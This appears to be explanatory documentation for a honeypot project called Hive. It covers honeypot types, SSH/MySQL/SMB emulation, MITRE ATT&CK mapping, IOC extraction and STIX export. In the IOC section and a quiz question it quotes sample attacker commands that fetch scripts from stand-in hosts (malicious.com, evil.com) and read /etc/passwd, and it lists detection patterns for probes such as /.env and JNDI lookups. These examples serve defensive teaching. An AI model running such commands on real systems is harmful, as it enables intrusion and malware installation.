# Security Concepts

## Honeypot Theory

A honeypot is a deliberately exposed system designed to attract attackers. Unlike production systems that try to keep intruders out, honeypots welcome them in and record everything they do. This creates a unique advantage: every interaction is suspicious. There are no false positives from legitimate users because legitimate users should never touch a honeypot.

Honeypots exist on a spectrum of interaction depth:

**Low interaction** honeypots simulate just enough of a service to log connection attempts. Think of a TCP listener that accepts SSH connections, records the client version string, and immediately disconnects. Tools like Honeyd work this way. They catch scanning and basic brute force attempts but an attacker who gets past the initial handshake will notice something is wrong.

**Medium interaction** honeypots implement enough protocol logic to sustain a conversation. An SSH honeypot accepts any password, presents a fake shell prompt, and responds to basic commands. This is what Hive implements. Attackers can run commands, download tools, and attempt lateral movement while the honeypot records every keystroke.

**High interaction** honeypots are actual systems, often VMs or containers, that run real operating systems with real vulnerabilities. Defenders instrument them with monitoring and let attackers fully compromise them. The SSH honeypot Cowrie can work this way: in its proxy mode, it passes the attacker on to a real system, such as one from its own pool of virtual machines, and records what happens there.

### Classification by Purpose

**Research honeypots** are deployed by security teams to study attack trends. The SANS Internet Storm Center runs a global network of sensors that feeds data into their daily reports. These honeypots aim to collect as much data as possible.

**Production honeypots** sit alongside real servers in a corporate network. Their goal is detection, not research. When something connects to a fake database server that nobody should know exists, it triggers an alert. Thinkst Canaries commercialized this concept.

## Protocol Emulation

Each protocol Hive simulates has specific elements that must be realistic enough to fool automated tools.

### SSH (RFC 4253)

The SSH handshake starts with both sides exchanging version strings. The server sends something like `SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10`. Automated tools check this string to determine what exploits to try. Hive uses a realistic Ubuntu OpenSSH banner rather than something obviously fake. The banner also has to fit everything else an attacker can read. This one belongs to Ubuntu 22.04, and so do the login message, the files in `/etc`, and the version of Apache that the web server claims to be.

After the version exchange, the protocol negotiates key exchange algorithms, generates session keys, and handles authentication. The critical decision is authentication policy: Hive accepts all passwords and records the credentials. This is how Cowrie and other SSH honeypots work. In a 2023 study of 221 Cowrie honeypots (Munteanu et al., "Fifteen Months in the Life of a Honeyfarm"), 38% of the sessions with a successful login ran no command at all. Only about 2% went on to use a URL, for example to download a tool.

### MySQL Wire Protocol

MySQL uses a binary protocol with packet framing. The server initiates with a Greeting packet containing the server version, a connection ID, and a random salt. The client answers with its username, but it never sends the password. It sends a hash of the password and the salt instead. Hive stores that hash with its salt, so a weak password can be found offline by trying candidates. When attackers attempt SQL queries, the honeypot returns plausible responses (server version, database lists) to keep the session alive.

The MySQL protocol is particularly interesting because attackers specifically look for exposed MySQL servers. In 2023, AhnLab documented how they install the DDoS bot Ddostf: scan for port 3306, guess a weak password, then load a malicious library as a user-defined function to run commands on the server.

### SMB Negotiate

SMB is the most complex protocol Hive touches, and intentionally the simplest implementation. A full SMB2 session requires handling 15+ message types. Hive only implements the negotiate phase: it reads the NetBIOS frame, detects whether the client speaks SMB1 or SMB2, returns a negotiate response, and closes. This is sufficient to detect scanning tools like nmap's smb-enum scripts and EternalBlue scanners, which was the exploit used in the 2017 WannaCry ransomware attack that hit over 200,000 systems across 150 countries.

## MITRE ATT&CK Mapping

The MITRE ATT&CK framework catalogs adversary tactics, techniques, and procedures (TTPs) observed in real-world attacks. Tactics represent the "why" (what the attacker is trying to achieve) and techniques represent the "how."

Hive detects techniques from several tactics:

**Reconnaissance (TA0043)**: Active Scanning (T1595) is detected when a web request carries the user agent of a scanner such as sqlmap, nikto, or masscan, and when a client sends an SMB negotiate request.

**Initial Access (TA0001)**: An SSH connection counts as External Remote Services (T1133), and a successful login to any service as Valid Accounts (T1078). Exploit Public-Facing Application (T1190) means an attack on the service itself. That is a web request for a file nobody should publish, such as `/.env` or `/.git/config`, or one that contains a path traversal, a NUL byte, or a JNDI lookup. It is also a Redis command such as `CONFIG SET`, and an attempt to open a tunnel through the SSH server.

**Discovery (TA0007)**: When a single IP contacts three different honeypot services within 60 seconds, Hive reports Network Service Discovery (T1046). A web request counts as a contact just like a connection to any other service.

**Credential Access (TA0006)**: Brute force attacks (T1110) are detected by counting authentication attempts per IP. Five or more login attempts within five minutes from the same source triggers a T1110 detection. Attempts on all services count together: SSH, FTP, and MySQL logins, Redis `AUTH`, and on the web HTTP Basic credentials, the WordPress and phpMyAdmin login forms, and WordPress XML-RPC calls. The threshold is a rule of thumb. A person who mistypes a password rarely needs five attempts, while the 6,297 addresses that attacked six SSH servers in a study from 2015 (Abdou et al., "What Lies Beneath? Analyzing Automated SSH Bruteforce Attacks") made about 2,700 attempts each on average.

**Execution (TA0002)**: When an attacker runs commands in the SSH shell, each command is classified. Running `uname -a` or `cat /proc/cpuinfo` maps to System Information Discovery (T1082). Running `wget` or `curl` to download tools maps to Ingress Tool Transfer (T1105). Running `crontab` maps to Scheduled Task/Job: Cron (T1053.003). Commands sent to FTP, MySQL, and Redis are stored but not classified, because none of them reaches a Unix shell.

**Impact (TA0040)**: Cryptocurrency mining commands (xmrig, stratum+tcp, cryptonight) map to Resource Hijacking (T1496). In 2021, Google looked at 50 Google Cloud instances that had recently been compromised: 86% of them were used to mine cryptocurrency.

## Indicator of Compromise (IOC) Extraction

An IOC is any artifact observed during an attack that can be used for detection. Hive extracts several IOC types:

**IP addresses**: Every source IP connecting to a honeypot is an IOC. Private/loopback addresses are filtered out. IPv4 and IPv6 are tracked separately with STIX indicator patterns (`[ipv4-addr:value = '..']`).

**URLs and domains**: Commands like `wget http://malicious.com/payload.sh` contain URLs that can be blocklisted. The regex pattern pulls URLs from shell commands, SQL and Redis commands, and the path, query, and body of web requests. The domain of each URL becomes an IOC of its own. URLs that point to private addresses or to names without a dot are left out, because nobody else could act on them.

**Tool signatures**: SSH client version strings and HTTP user-agent headers reveal the attacker's tooling. The user agent of a known attack tool such as sqlmap or nikto is stored as an IOC. The tool family, which includes SSH libraries like paramiko, is stored with the attacker. Identifying it helps correlate attacks from the same campaign even when source IPs differ.

Captured credentials are not IOCs, because a password such as `root/admin` identifies no attacker. They are still worth studying, so Hive keeps them in a table of their own. Username/password pairs reveal which credential lists are in active use by botnets. The top of such lists hardly changes: well known defaults like `root` and `admin` lead it, as the SANS Internet Storm Center noted in October 2024. The entries further down say more, because many of them belong to one particular router or camera.

## Threat Intelligence Standards

### STIX 2.1

Structured Threat Information eXpression (STIX) is the standard format for sharing cyber threat intelligence. Hive exports IOCs as STIX 2.1 bundles containing Indicators, a type of STIX Domain Object (SDO). Each indicator includes a STIX pattern expression, confidence score, valid-from timestamp, and labels.

Platforms like MISP and OpenCTI can directly ingest STIX bundles. This means honeypot data can automatically feed into an organization's threat intelligence pipeline without manual processing.

### Firewall Blocklists

For immediate defensive action, Hive generates IP blocklists in formats directly consumable by common infrastructure: iptables rules (ip6tables for IPv6 addresses), nginx deny directives, plain text (one IP per line), and CSV with metadata. A SOC team can export a blocklist from the dashboard and apply it to perimeter firewalls within minutes of observing an attack.

## Real World Incidents

**2017 WannaCry**: On the weekend of the outbreak, a French researcher put a honeypot online that looked like a vulnerable Windows machine. The worm infected it over SMB six times in 90 minutes, once only three minutes after a reset. The kill switch did not come from a honeypot: Marcus Hutchins (MalwareTech) found an unregistered domain in a sample of the malware and registered it to track infections, which stopped the ransomware from spreading further.

**2021 Log4Shell (CVE-2021-44228)**: Within hours of disclosure, honeypots detected mass scanning for the Log4j vulnerability. GreyNoise saw its first attempts on December 9, from two IP addresses. The next day, the hits on each of its sensors rose fivefold within two hours.

**2023 MOVEit Transfer (CVE-2023-34362)**: The Cl0p ransomware group used a SQL injection in MOVEit Transfer from May 27, four days before it was publicly known. GreyNoise then looked through the older data of its sensors and found scans for the MOVEit login page, `/human.aspx`, as early as March 3. It advised organizations to check the past 90 days for signs of a compromise, not just the 30 days that the vendor had named.

## Testing Your Understanding

1. Why does a medium-interaction SSH honeypot accept any password? What would change if it only accepted specific credentials?
2. An attacker connects to the SSH honeypot, runs `id`, `cat /etc/passwd`, `wget http://evil.com/bot.sh`, and `crontab -e`. Which MITRE ATT&CK techniques does this sequence represent?
3. Why is the SMB implementation limited to negotiate-only? What additional attack data would a full SMB2 session implementation capture?

## Further Reading

**Essential:**
- MITRE ATT&CK for Enterprise: https://attack.mitre.org/
- STIX 2.1 Specification: https://docs.oasis-open.org/cti/stix/v2.1/stix-v2.1.html
- Cowrie SSH/Telnet Honeypot: https://github.com/cowrie/cowrie

**Deep Dive:**
- "Know Your Enemy" series by The Honeynet Project
- RFC 4253 (SSH Transport Layer) and RFC 4252 (SSH Authentication)
- T-Pot multi-honeypot platform by Deutsche Telekom Security
